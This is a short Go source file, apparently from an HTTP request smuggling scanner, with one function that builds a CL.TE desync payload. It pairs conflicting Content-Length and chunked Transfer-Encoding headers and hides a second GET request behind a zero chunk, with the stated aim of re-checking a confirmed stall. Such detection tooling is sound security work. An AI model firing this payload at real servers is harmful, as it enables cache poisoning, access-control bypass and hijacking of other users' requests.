package payloads

import (
	"fmt"

	"github.com/R0X4R/smuggler/pkg"
)

// CLTEDiff smuggles a full GET behind a zero chunk so a confirmed stall can be re-checked.
func CLTEDiff(t *pkg.Target, headers []string, missing string) []byte {
	body := fmt.Sprintf("0\r\n\r\nGET %s HTTP/1.1\r\nHost: %s\r\nX-Ignore: x", missing, t.HostHeader)
	framing := fmt.Sprintf("Content-Length: %d\r\nTransfer-Encoding: chunked\r\n", len(body))
	return []byte(head(t, headers, framing) + body)
}
